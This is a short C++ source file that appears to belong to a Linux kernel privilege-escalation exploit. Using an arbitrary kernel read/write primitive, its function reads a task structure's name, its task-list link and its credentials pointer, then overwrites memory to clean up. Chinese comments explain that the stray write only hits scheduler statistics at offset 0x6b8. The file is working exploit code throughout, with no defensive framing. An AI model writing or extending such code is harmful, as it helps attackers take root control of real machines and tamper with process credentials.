#include "../tools.h"
#include "const.h"
#include "../const.h"
#include "../prim/prim.h"
#include "misc.h"

void read_comm_prev(unsigned long task, unsigned long &comm, unsigned long &prev_list_head) {
    std::vector<unsigned long> data;
    Prim::getInstance().read_rt(task + OFF_READ_BASE, data, READ_QWORDS, 0);
    comm = data[IDX_COMM];
    prev_list_head = data[IDX_TASKS_PREV];
    parent_task_cred = data[IDX_CRED];
    if (!getenv("SKIP_ZERO_WRITE")) Prim::getInstance().write_rt(task + OFF_READ_BASE, 0, 2); //寄生写改成0
    // SKIP_ZERO_WRITE: 寄生写踩的只是 sched_info 的统计字段(0x6b8)，不修也没功能影响
}
